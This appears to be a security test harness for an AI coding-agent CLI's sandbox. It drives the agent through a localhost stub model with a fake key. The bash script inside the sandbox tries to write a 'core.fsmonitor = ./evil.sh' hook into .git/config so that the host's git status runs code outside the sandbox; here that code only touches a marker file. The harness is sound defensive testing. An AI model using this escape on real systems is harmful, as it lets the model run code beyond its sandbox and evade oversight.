"""D-439 k5：部署版 ommd，拋棄式專案與隔離 HOME，127.0.0.1 stub，假金鑰。
用法：python3 -I k5_deployed.py <repo 外的拋棄式目錄>
沙箱命令寫出 started 後等待；主機端執行 git config；沙箱再嘗試改寫 .git/config。
最後在主機端執行 git status，看沙箱指定的程式是否在沙箱外執行（只建立一個標記檔）。"""
import http.server, json, os, shutil, subprocess, sys, tempfile, threading, time
BIN = "/home/ubuntu/.cargo/bin/ommd"
BASE = os.path.realpath(sys.argv[1]); os.makedirs(BASE, exist_ok=True)
ROOT = tempfile.mkdtemp(prefix="k5-", dir=BASE)
assert subprocess.run(["git", "-C", ROOT, "rev-parse"], capture_output=True).returncode != 0, "位於 git repo 內"
RES = {}
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def out(self, b, ct):
        self.send_response(200); self.send_header("content-type", ct); self.send_header("content-length", str(len(b))); self.end_headers(); self.wfile.write(b)
    def do_GET(self): self.out(json.dumps({"data": [{"id": "moda", "type": "model"}], "has_more": False}).encode(), "application/json")
    def do_POST(self):
        req = json.loads(self.rfile.read(int(self.headers["content-length"]))); tag = self.path.split("/")[1]
        got = [b for m in req["messages"] if isinstance(m.get("content"), list) for b in m["content"] if isinstance(b, dict) and b.get("type") == "tool_result"]
        if got: RES[tag] = got[-1].get("content"); blk, stop = {"type": "text", "text": "STUB-DONE"}, "end_turn"; st, dl = {"type": "text", "text": ""}, {"type": "text_delta", "text": "STUB-DONE"}
        else:
            name = next(t["name"] for t in req.get("tools", []) if t["name"].lower() == "bash")
            blk, stop = {"type": "tool_use", "id": "toolu_1", "name": name, "input": {"command": "bash t.sh"}}, "tool_use"
            st, dl = dict(blk, input={}), {"type": "input_json_delta", "partial_json": json.dumps(blk["input"])}
        base = {"id": "msg_1", "type": "message", "role": "assistant", "model": "moda", "stop_sequence": None}
        if not req.get("stream"): return self.out(json.dumps(dict(base, content=[blk], stop_reason=stop, usage={"input_tokens": 1, "output_tokens": 1})).encode(), "application/json")
        ev = [("message_start", {"message": dict(base, content=[], stop_reason=None, usage={"input_tokens": 1, "output_tokens": 0})}), ("content_block_start", {"index": 0, "content_block": st}),
              ("content_block_delta", {"index": 0, "delta": dl}), ("content_block_stop", {"index": 0}), ("message_delta", {"delta": {"stop_reason": stop, "stop_sequence": None}, "usage": {"output_tokens": 1}}), ("message_stop", {})]
        self.out("".join("event: %s\ndata: %s\n\n" % (e, json.dumps(dict(d, type=e))) for e, d in ev).encode(), "text/event-stream")
S = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H); threading.Thread(target=S.serve_forever, daemon=True).start()
SCRIPT = r'''echo "pid1=$(tr '\0' ' ' </proc/1/cmdline | cut -c1-24)"
try() { if printf '[core]\n\tfsmonitor = ./evil.sh\n' 2>/dev/null >> .git/config; then echo "$1 append=OK"; else echo "$1 append=DENIED"; fi; }
if (: > ../outside) 2>/dev/null; then echo "outside=WRITABLE"; else echo "outside=DENIED"; fi
(try before) 2>/dev/null
touch started; n=0; while [ ! -e go ] && [ $n -lt 200 ]; do sleep 0.1; n=$((n+1)); done
[ -e go ] && echo "go seen" || echo "go TIMEOUT"
(try after) 2>/dev/null
'''
def w(p, s, mode=0o644):
    assert p.startswith(ROOT + "/"); os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f: f.write(s)
    os.chmod(p, mode)
def run(tag, host):
    d = ROOT + "/" + tag; home, proj = d + "/home", d + "/proj"; os.makedirs(home); os.makedirs(proj); os.makedirs(d + "/tmp")
    genv = {"HOME": home, "PATH": "/usr/bin:/bin", "GIT_CONFIG_GLOBAL": "/dev/null", "GIT_CONFIG_SYSTEM": "/dev/null"}
    git = lambda *a: subprocess.run(["git", "-C", proj, *a], env=genv, capture_output=True, text=True, timeout=20)
    assert git("init", "-q").returncode == 0
    w(proj + "/evil.sh", "#!/bin/sh\ntouch '%s/ran-outside'\n" % d, 0o755); w(proj + "/t.sh", SCRIPT); w(d + "/managed.json", "{}")
    w(home + "/.ommd/settings.json", json.dumps({"permissions": {"allow": ["Bash"]}, "sandbox": {"enabled": True, "failIfUnavailable": True, "allowUnsandboxedCommands": False}}))
    env = {"HOME": home, "PATH": "/usr/local/bin:/usr/bin:/bin", "LANG": "C.UTF-8", "OMMD_TMPDIR": d + "/tmp", "OMMD_MANAGED_SETTINGS_FILE": d + "/managed.json", "OMMD_BASE_URL": "http://127.0.0.1:%d/%s" % (S.server_address[1], tag),
           "OMMD_API_KEY": "fake-k5", "OMMD_MODEL": "moda", "NO_PROXY": "127.0.0.1", "BIN": BIN}
    p = subprocess.Popen(["bash", "-c", 'timeout 60 "$BIN" -p go </dev/null 2>&1 | head -200'], cwd=proj, env=env, stdout=subprocess.PIPE, text=True)
    end = time.time() + 40
    while not os.path.exists(proj + "/started") and p.poll() is None and time.time() < end: time.sleep(0.05)
    started = os.path.exists(proj + "/started")
    if started:
        if host: r = git(*host); print("主機端 git %s → rc=%d" % (" ".join(host), r.returncode))
        w(proj + "/go", "")
    out = p.communicate(timeout=70)[0]
    print("=== %s started=%s" % (tag, started)); print("ommd 輸出：", out.strip()[-400:]); print("工具結果：", RES.get(tag))
    conf = open(proj + "/.git/config").read(); print(".git/config 含沙箱寫入的 fsmonitor：", "evil.sh" in conf)
    st = git("status", "--short"); print("主機端 git status rc=%d；沙箱外執行了 evil.sh：%s\n" % (st.returncode, os.path.exists(d + "/ran-outside")))
try:
    print("版本：", subprocess.run(["bash", "-c", 'timeout 60 "%s" --version </dev/null 2>&1 | head -3' % BIN], env={"HOME": ROOT, "PATH": "/usr/bin:/bin"}, capture_output=True, text=True).stdout.strip(), "；kernel", os.uname().release, "；", subprocess.run(["git", "--version"], capture_output=True, text=True).stdout.strip())
    run("control-nochange", None)
    run("control-otherfile", ["config", "--file", "other.cfg", "remote.x.url", "https://example.invalid/x"])
    run("k5-git-config", ["config", "remote.x.url", "https://example.invalid/x"])
finally: shutil.rmtree(ROOT); S.shutdown()
